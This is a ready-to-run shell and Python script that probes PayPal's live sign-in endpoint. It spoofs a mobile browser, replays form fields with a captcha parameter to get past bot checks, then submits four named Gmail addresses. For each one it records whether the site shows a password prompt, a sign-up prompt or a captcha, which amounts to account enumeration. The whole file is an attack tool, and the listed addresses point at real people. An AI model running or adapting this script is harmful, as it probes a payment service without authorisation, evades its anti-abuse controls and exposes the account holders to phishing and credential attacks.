#!/bin/bash
rm -f out.log
python3 - <<'PY' 2>&1 | tee out.log
import re, http.cookiejar, urllib.request, urllib.parse, json
B='https://www.'+'paypal.com'
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 16_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Mobile/15E148 Safari/604.1'
cj=http.cookiejar.CookieJar(); op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
def go(url,data=None,extra=None):
    h={'User-Agent':UA,'Accept':'text/html,application/xhtml+xml,application/json;q=0.9','Accept-Language':'en-US,en;q=0.9','Origin':B}
    if extra: h.update(extra)
    if data is not None:
        h['Content-Type']='application/x-www-form-urlencoded'
        if isinstance(data,dict): data=urllib.parse.urlencode(data).encode()
    req=urllib.request.Request(url,data=data,headers=h,method='POST' if data is not None else 'GET')
    try:
        with op.open(req,timeout=45) as f: return f.status,f.read().decode(errors='replace')
    except urllib.error.HTTPError as e: return e.code,e.read().decode(errors='replace')
    except Exception as e: return 0,str(e)
def fields(txt):
    d={}
    for m in re.finditer(r'<input[^>]*>',txt):
        t=m.group(0); n=re.search(r'name="([^"]+)"',t); v=re.search(r'value="([^"]*)"',t)
        if n: d[n.group(1)]=v.group(1) if v else ''
    return d
U=B+'/signin?country.x=US&locale.x=en_US'
st,t=go(U); print('GET1',st,len(t),'emailbox',('login_email' in t))
if 'login_email' not in t:
    f=fields(t); st,t=go(U+'&adsddcaptcha=1',f); print('POSTdd1',st,len(t),'emailbox',('login_email' in t))
    if 'login_email' not in t:
        st,t=go(B+'/signin?adsddcaptcha=1',f); print('POSTdd2',st,len(t),'emailbox',('login_email' in t))
open('sd.html','w').write(t)
base=dict(fields(t))
for e in ['sharpstudentdocuments@gmail.com','examsguide3@gmail.com','themanpappylove@gmail.com','2@gmail.com']:
    data=dict(base); data['login_email']=e
    s2,t2=go(U,data,{'X-Requested-With':'XMLHttpRequest','Accept':'application/json, text/plain, */*','Referer':U})
    low=t2.lower()
    print('==',e,'st',s2,'len',len(t2),'PW',('type="password"' in low or 'login_password' in low),'CREATE',('sign up' in low or 'create an account' in low or 'not_found' in low),'CAP',('captcha' in low or 'challenge' in low))
    print('  head',t2[:200].replace('\n',' '))
PY
